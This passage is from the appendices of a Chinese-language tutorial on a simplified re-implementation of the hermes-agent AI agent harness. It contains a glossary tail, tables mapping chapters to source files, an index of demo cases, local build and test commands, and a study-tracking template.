| MCP | Model Context Protocol | 外部工具服务器协议；握手后把远端工具动态注册进注册表，断线则摘除 | 第 22 章 |  |  |
| 子代理委派 | `delegate_task` / `delegate_tasks` | 以隔离上下文起子 agent，独立预算（`delegation.max_iterations`：文档口径默认 50，锁定源码未配置即不限；mini 取 50），结果作为一条工具结果按序回填 | 第 23 章 |  |  |
| Cron 任务 | `CronJob` | `jobs.json` 里的定时 agent 任务：schedule / prompt / skills / deliver；每次触发新建无历史 `AIAgent` | 第 24 章 |  |  |
| 调度表达式 | `every:Ns\ | m\ | h` / 5 段 cron | 两种写法；mini 解析器不支持 `d` 单位（需拆成 `h` 或 5 段 cron） | 第 24 章 |
| 无人值守 | unattended | cron / gateway / 子代理三条路径上没有人可回答审批的那一刻；靠 `write_approval`、`lock`、allowlist、后端沙箱兜底 | 第 25 章 |  |  |
| 人格文件 | `SOUL.md` | 身份与个性文本；与 `AGENTS.md` / `.hermes.md` / `MEMORY.md` / `USER.md` 的写入方与缓存位置各不相同 | 第 26 章 |  |  |
| 回调总线 | `CallbackBus` | 8 类回调：tool_progress / thinking / reasoning / clarify / step / stream_delta / tool_generated / status | 第 27 章 |  |  |
| 快照校验 | snapshot check | 每个 demo 的确定性输出存 `outputs/expected/<stem>.txt`，`run_all.py --check` 逐字节比对 | 前言 |  |  |

# 附录 B 真实源码定位表

基线：`NousResearch/hermes-agent`，`main` 锁定 commit `9286307440b6863055f4bba3e2e643b0f7beead5`；本地参考目录 `_refs/hermes-agent`（`word/build_word.py` 的 `REAL_SRC` 默认值，可用环境变量 `HERMES_SRC_ROOT` 覆盖）。行号只对该 commit 有效。

| 章 | 真实源码锚点（文件:行） | `mini_hermes` 模块 | 案例 |
|---|---|---|---|
| 0.1 | `pyproject.toml`、`run_agent.py:216`（class AIAgent）、`justfile` | 全包 | — |
| 0.2 | `agent/system_prompt.py:4-8`（三层注释）、`agent/iteration_budget.py:26`、`agent/turn_facade.py:45,263` | `prompt.py` `loop.py` | `prelude_frozen_prompt.py` |
| 0.3 | `agent/anthropic_message_convert.py`、`agent/codex_responses_adapter.py`、`tools/calls.py` | `message.py` | `prelude_message_alternation.py` |
| 0.4 | `gateway/run.py:3073`（GatewayRunner）、`cron/scheduler.py`、`agent/curator.py:210` | 全包 | — |
| 1 | `run_agent.py:216`、`agent/turn_facade.py:45,263`（run_conversation / chat） | `entries.py` | `demo_01_five_entries.py` |
| 2 | `gateway/platforms/event.py:104`（MessageEvent）、`gateway/run_inbound.py:1374`（_handle_message）、`gateway/authz_mixin.py:973`（pairing） | `gateway.py` | `demo_02_gateway_routing.py` |
| 3 | `persistence/sqlite/`、`persistence/sqlite/conversation/search.py`、`session_retention.py` | `session.py` | `demo_03_session_lineage.py` |
| 4 | `hermes_cli/plugins.py:288`（PluginManager）、`hermes_cli/plugins.py:1033`（discover_plugins）、`hermes_constants.py` | `config.py` `plugins.py` | `demo_04_profiles_plugins.py` |
| 5 | `acp_adapter/session.py`、`acp_adapter/entry.py`、`batch_runner.py`、`agent/trajectory.py:93` | `entries.py` | `demo_05_acp_batch.py` |
| 6 | `agent/conversation_loop.py:1802`（run_conversation）、`agent/conversation_loop.py:805`（_restore_or_build_system_prompt）、`agent/turn_*.py` | `loop.py` | `demo_06_turn_lifecycle.py` |
| 7 | `agent/iteration_budget.py:26,60`、`agent/conversation_loop.py:136`（_maybe_inject_run_budget_wrapup）、`run_agent.py:253-266` | `loop.py` `message.py` | `demo_07_interrupt_parallel_budget.py` |
| 8 | `hermes_cli/config_defaults.py:748`（api_mode 三值）、`agent/agent_init.py:281`（_resolve_api_mode）、`agent/provider_registry.py`、`agent/credential_pool/`、`agent/anthropic_adapter.py`、`agent/codex_responses_adapter.py` | `provider.py` | `demo_08_three_api_modes.py` |
| 9 | `hermes_cli/config_defaults.py`（fallback_providers）、`agent/agent_init_fallback.py`、`agent/auxiliary_fallback_recovery.py`、`agent/credential_pool/` | `provider.py` | `demo_09_fallback_refresh.py` |
| 10 | `agent/system_prompt.py:4-8,845-875`、`agent/system_prompt.py:369`（_skills_prompt）、`agent/prompt_builder.py:220`（build_memory_guidance）、`agent/prompt_caching.py:18` | `prompt.py` `persona.py` | `demo_10_prompt_tiers.py` |
| 11 | `agent/context_compressor.py`、`agent/turn_context_compaction.py`、`agent/context_engine/contract.py:182`、`hermes_cli/config_defaults.py:569`（threshold 0.50） | `compaction.py` `prompt.py` | `demo_11_compress_cache.py` |
| 12 | `tools/memory_tool_store.py:269,280`（MemoryStore）、`tools/memory_tool.py:223`（memory_tool）、`hermes_cli/config_defaults.py:1256-1257` | `memory.py` | `demo_12_bounded_memory.py` |
| 13 | `tools/session_search_tool.py`、`tools/session_search_tool.py:143`（_resolve_to_parent）、`persistence/sqlite/conversation/search.py` | `session.py` | `demo_13_session_search.py` |
| 14 | `tools/skill_manager_tool.py:896`（skill_manage）、`tools/skill_linter.py`、`tools/skill_lock.py`、`tools/skills_tool.py`、`agent/learn_prompt.py` | `skills.py` | `demo_14_skill_authoring.py` |
| 15 | `agent/curator.py:210`（apply_automatic_transitions）、`agent/curator.py:293`（CURATOR_REVIEW_PROMPT）、`agent/curator_backup.py:183`（snapshot_skills） | `curator.py` | `demo_15_curator_lifecycle.py` |
| 16 | `agent/memory_provider.py:131`（MemoryProvider ABC）、`agent/memory_manager.py:205`（MemoryManager）、`agent/context_engine/contract.py:182` | `memory.py` `plugins.py` | `demo_16_memory_provider.py` |
| 17 | `agent/trajectory.py:57`（redact）、`agent/trajectory.py:93`（save_trajectory）、`batch_runner.py` | `trajectory.py` | `demo_17_trajectory_export.py` |
| 18 | `tools/registry.py:129`（discover_builtin_tools）、`tools/registry.py:152`（ToolEntry）、`tools/registry.py:50`（_MAX_TOOL_ERROR_CHARS）、`tools/calls.py:71`（_AGENT_LOOP_TOOLS） | `registry.py` | `demo_18_registry.py` |
| 19 | `tools/terminal_tool.py`、`terminal_backends/backends.py`（内建 local / docker / modal / daytona / vercel_sandbox / ssh / device；singularity 等走插件目录注册） | `execution.py` | `demo_19_execution_backends.py` |
| 20 | `tools/browser_cdp_tool.py`、`tools/browser_supervisor.py`、`tools/code_execution_tool.py` | `execution.py` | `demo_20_web_browser.py` |
| 21 | `tools/approval.py`（薄门面）、`tools/approval_yolo.py`、`tools/approval_wrappers.py`、`tools/calls.py:259`（_pre_dispatch_guards） | `approval.py` | `demo_21_danger_approval.py` |
| 22 | `tools/mcp_tool_agent.py`、`tools/mcp_tool_discovery.py`、`tools/mcp_oauth.py` | `registry.py` `plugins.py` | `demo_22_mcp_dynamic.py` |
| 23 | `tools/delegate_task_tool.py`、`tools/delegate_tool_tasks.py`、`agent/subagents/` | `subagent.py` | `demo_23_delegate_subagent.py` |
| 24 | `cron/jobs.py`、`cron/scheduler.py`、`cron/job_definition.py`、`cron/occurrences.py`、`gateway/cron_fire.py` | `cron.py` | `demo_24_cron_job.py` |
| 25 | `gateway/authz_mixin.py`、`tools/skill_lock.py`、`tools/approval_yolo.py`、`hermes_cli/config_defaults.py:1252-1254` | `approval.py` `curator.py` `gateway.py` | `demo_25_unattended_safety.py` |
| 26 | `agent/prompt_builder.py:138,166,830`、`agent/display.py` | `persona.py` `prompt.py` | `demo_26_soul_persona.py` |
| 27 | `run_agent.py:253-266`（回调参数）、`agent/display.py` | `callbacks.py` | `demo_27_callbacks_trace.py` |
| 28 | 串联 `gateway/run.py`、`tools/memory_tool.py`、`tools/skill_manager_tool.py`、`agent/curator.py`、`cron/scheduler.py`、`tools/session_search_tool.py` | 全包 | `demo_28_learning_loop_capstone.py` |
| 29 | `tools/memory_tool_store.py:175,196,432`、`agent/curator_backup.py`、`agent/system_prompt.py:4-8` | 全包 | `demo_29_tradeoffs.py` |
| 30 | `gateway/`、`cron/`、`terminal_backends/` | 全包 | `demo_30_compare_harnesses.py` |
| 31 | —（用 `demo_28` 的事件链讲） | — | `demo_28` / `demo_29` |

口径对照（文档 vs 锁定源码，讲义遇到冲突以此为准）

| 主题 | 文档口径 | 锁定源码口径 | 本教程处理 |
|---|---|---|---|
| 记忆工具动作 | add / replace / remove | `tools/memory_tool.py:108` 的 `_STORE_ACTIONS` 还有 `patch` 与批量 `operations` | 写“文档三动作 + 源码 patch/批量”；mini 实现 add/replace/patch/remove |
| `agent.max_turns` 默认 | “默认 500” | `hermes_cli/config.py:1546` `resolve_turn_limit(raw, default=TURN_LIMIT_UNLIMITED)` 未配置即不限；`agent/AGENTS.md:15` 写 default 500 | 两写；mini 为教学取 500 |
| 上下文引擎 | “context_engine.py” | 实际是包 `agent/context_engine/`（`contract.py:182` ContextEngine ABC） | 写真实路径 |
| `skill_commands.py` | 独立文件 | 不存在；技能命令在 `hermes_cli/cli_commands_mixin.py`、`tools/skills_tool.py` 等 | 附真实路径 |
| 压缩阈值 | 预检 50%、Gateway 轮间 85% | `config_defaults.py:569` `"threshold": 0.50` 确认；85% 属 Gateway hygiene 侧配置 | 分别引用 |
| 回调数量 | “8 类回调” | `run_agent.py:253-266` 有 20+ 个回调形参 | 说明“按职责归并为 8 类” |
| 终端后端 | 7 种：local / docker / ssh / daytona / modal / singularity / vercel sandbox | `terminal_backends/backends.py` 的 `_ENV_BUILDERS` 内建 local、docker、modal、daytona、vercel_sandbox、ssh、device；singularity 属插件目录注册后端 | 写“内建 7 个（含 device）+ 插件注册” |
| `delegation.max_iterations` | “默认 50” | `agent/subagents/config.py` `_get_max_iterations()` 走 `resolve_turn_limit`，未配置为不限 | 两写；mini 取 50 |
| 审批模块 | `tools/approval.py`、`approval_yolo.py`、`approval_wrappers.py` | 均为薄 shim，实现在 `approval/` 包（`gate.py`、`yolo.py`、`write_approval.py`） | 写“门面在 tools/，实现看 approval/ 包” |

# 附录 C 案例索引（32 个）

`prelude 2 个 + demo_01..30`，每个案例对应一份确定性快照 `outputs/expected/<同 stem>.txt`。运行单个案例：`python demos\<stem>.py`；全量校验：`python demos\run_all.py --check`。

| # | 案例文件（`demos/`） | 章 | 主题一句话 | 用到的主要 mini 模块 |
|---|---|---|---|---|
| P1 | `prelude_frozen_prompt.py` | 0.2 | 会话开始时冻结 system prompt；中途改记忆不影响本轮 | `prompt.py` `memory.py` |
| P2 | `prelude_message_alternation.py` | 0.3 | 合法/非法消息序列与工具对校验 | `message.py` |
| 1 | `demo_01_five_entries.py` | 1 | 同一 `AIAgent` 经库 / CLI / Gateway / ACP / Batch 五种入口调用，比对事件与历史 | `entries.py` `loop.py` |
| 2 | `demo_02_gateway_routing.py` | 2 | 授权、DM 配对、会话键隔离、hook 改写、镜像与斜杠命令 | `gateway.py` |
| 3 | `demo_03_session_lineage.py` | 3 | SQLite 持久化、FTS5 召回、压缩父子血缘、重启恢复 | `session.py` `compaction.py` |
| 4 | `demo_04_profiles_plugins.py` | 4 | 两个 profile 目录隔离；插件三种来源发现、注册工具/hook/命令、单选冲突、坏插件隔离 | `config.py` `plugins.py` |
| 5 | `demo_05_acp_batch.py` | 5 | ACP 三段 JSON-RPC + 按行 `serve()` + 未知方法 -32601 + 批量三任务 | `entries.py` |
| 6 | `demo_06_turn_lifecycle.py` | 6 | 单轮生命周期九步逐事件断言 + 预算耗尽 | `loop.py` |
| 7 | `demo_07_interrupt_parallel_budget.py` | 7 | 中途打断不污染历史；三工具并发按序回填；预算耗尽摘要 | `loop.py` |
| 8 | `demo_08_three_api_modes.py` | 8 | 三种 api_mode 解析优先级与 wire 双向转换 | `provider.py` |
| 9 | `demo_09_fallback_refresh.py` | 9 | 429 切换、401 先刷新凭据再切换、回退耗尽 | `provider.py` |
| 10 | `demo_10_prompt_tiers.py` | 10 | 三层 prompt、冻结快照、volatile 临时层 | `prompt.py` |
| 11 | `demo_11_compress_cache.py` | 11 | 60 条历史触发压缩：切点不拆工具对、子会话血缘、缓存断点在稳定前缀 | `compaction.py` `prompt.py` |
| 12 | `demo_12_bounded_memory.py` | 12 | 有界记忆写满拒绝、old_text 子串匹配、不静默丢数据 | `memory.py` |
| 13 | `demo_13_session_search.py` | 13 | 三次会话埋事实，FTS5 找回并生成带出处摘要、截断 | `session.py` |
| 14 | `demo_14_skill_authoring.py` | 14 | 自动起草技能、lint 报错、写入审批通过后落盘并被下一会话索引命中 | `skills.py` |
| 15 | `demo_15_curator_lifecycle.py` | 15 | Curator 归档过期、合并重叠、lock 拒绝写入、备份存在 | `curator.py` `skills.py` |
| 16 | `demo_16_memory_provider.py` | 16 | 挂一个假外部记忆提供者：召回注入位置、与内置记忆互不覆盖、单选冲突 | `memory.py` `plugins.py` |
| 17 | `demo_17_trajectory_export.py` | 17 | 会话导出 ShareGPT 轨迹：结构校验、脱敏、批量导出 | `trajectory.py` |
| 18 | `demo_18_registry.py` | 18 | 导入即注册、缺登记检测、check_fn 门控与 TTL、统一错误包装 | `registry.py` |
| 19 | `demo_19_execution_backends.py` | 19 | 本地 + 假容器两个后端跑同一命令：cwd、挂载、环境透传、输出截断 | `execution.py` |
| 20 | `demo_20_web_browser.py` | 20 | 假搜索与假 CDP：多步浏览器操作、对话框拦截、结果截断 | `execution.py` `registry.py` |
| 21 | `demo_21_danger_approval.py` | 21 | 8 条危险规则、审批拒绝不执行、pre/post hook 改写与拒绝 | `approval.py` |
| 22 | `demo_22_mcp_dynamic.py` | 22 | 假 MCP 握手→列工具→调用→断线，注册表动态增删 | `registry.py` |
| 23 | `demo_23_delegate_subagent.py` | 23 | 父代理并行委派两个子任务：隔离历史、独立预算、顺序回填、深度守卫 | `subagent.py` `loop.py` |
| 24 | `demo_24_cron_job.py` | 24 | 假时钟推进两次触发：每次新建无历史 agent、注入技能、投递、更新 next_run | `cron.py` |
| 25 | `demo_25_unattended_safety.py` | 25 | 同一流程在交互 / cron 无人值守 / 加 lock 三种配置下的不同结局 | `approval.py` `skills.py` `curator.py` `gateway.py` |
| 26 | `demo_26_soul_persona.py` | 26 | SOUL.md 与上下文文件的边界；同一回合在 CLI 与聊天平台两套渲染器输出 | `persona.py` `prompt.py` `callbacks.py` |
| 27 | `demo_27_callbacks_trace.py` | 27 | 录制 8 类回调时间线，定位慢工具与一次回退 | `callbacks.py` `loop.py` |
| 28 | `demo_28_learning_loop_capstone.py` | 28 | 跨两次会话 + 一次 cron 的学习闭环事件链与最终技能/记忆快照 | 全包 |
| 29 | `demo_29_tradeoffs.py` | 29 | 逐条演示六类代价（写满丢信息、技能退化、并发一致性、缓存冻结、审批缺口、多平台成本） | 全包 |
| 30 | `demo_30_compare_harnesses.py` | 30 | 同一“每周整理 + 跨平台”任务跑 mini_hermes 与简化一次性编码 agent 的差异清单 | 全包 |

# 附录 D 命令速查与测试清单

在工程根 `D:\日常办公\harness-tutorial\hermes_agent_tutorial` 下执行（Windows PowerShell 建议先设编码）：

```
$env:PYTHONIOENCODING = 'utf-8'

# 单个案例（默认与快照比对，不一致非零退出）
python demos\demo_28_learning_loop_capstone.py

# 全量 32 个案例快照校验
python demos\run_all.py --check

# 只跑部分（子串匹配）
python demos\run_all.py --check demo_1

# 刷新快照（仅在确认输出变化是有意且正确时）
python demos\run_all.py --update

# 单元测试（标准库 unittest，零第三方依赖）
python -m unittest discover tests -q
python -m unittest tests.test_loop -v

# 校验讲义里的 include 指令（文件存在、行号不越界、区间 ≤70 行）
python word\check_includes.py

# 重建 Word 讲义（需要本机有 _refs\hermes-agent 或设置 HERMES_SRC_ROOT）
python word\build_word.py

# 打包源码 zip
python scripts\make_zip.py
```

测试与校验口径（本机实测，Python 3.13.16）

| 项 | 数量 | 说明 |
|---|---|---|
| `mini_hermes` 模块 | 22 个 `.py`（1 个 `__init__.py` + 21 个模块），约 3 900 行 | 零第三方依赖；`sqlite3` 自带 FTS5 |
| 离线案例 | 32 个（prelude 2 + demo_01..30） | 每个都会生成 `outputs/expected/<stem>.txt` 快照 |
| 快照 | 32 份 | `run_all.py --check` 归一化后逐行比对 |
| 单元测试 | 345 个用例、23 个文件（`test_*.py` 22 个 + `_helpers.py`） | `python -m unittest discover tests -q` → `OK`（无 expectedFailure） |
| 测试确认并修复的缺陷 | 2 处 | D-02 并发委派共享 sqlite 连接 → `SessionStore._lock` 串行化；D-03 `redact_enabled=False` 被绕过 → `_one()` 只 strip。详见 `docs/test_report.md` |
| 讲义内容文件 | 9 个 Markdown（`word\content\00_intro.md` … `07_appendix.md`） | `python word\build_word.py` 拼成 docx |

# 附录 E 学习进度与记录模板

按篇推进时建议在本地维护一份进度表（可复制到任何 Markdown 工具里），每章一行、学完打勾，并把“自己答错的自测题”记在备注里——面试前只看这张表和错误项。

```
| 章 | 案例 | 能否徒手画链路 | 自测题自评(1-5) | 错题/卡点 | 日期 |
|----|------|----------------|----------------|-----------|------|
| 0.2 | prelude_frozen_prompt |  |  |  |  |
| 1 | demo_01_five_entries |  |  |  |  |
...
| 31 | demo_28 + demo_29 |  |  |  |  |
```

每章的三条自检问题（不看书能答出来才过关）

1. 这一章的核心状态放在哪个对象 / 哪张表 / 哪个文件里？谁写它、谁读它？

2. 如果把这个机制去掉，会出现什么故障？（对应第 29 章的“代价”）

3. 用一句话说清“真实源码怎么做 → mini_hermes 怎么简化 → 简化丢了什么”。

去重与复盘记录模板（每周一次）

```
## 2026-W__ 复盘
- 本周学完：第 __–__ 章，跑了 __ 个案例（--check 全绿）
- 讲不清的地方（要回看的源码锚点）：______
- 面试自测：30 秒 / 3 分钟 / 10 分钟三档各讲一遍，卡在哪一档：______
- 下一步：______
```
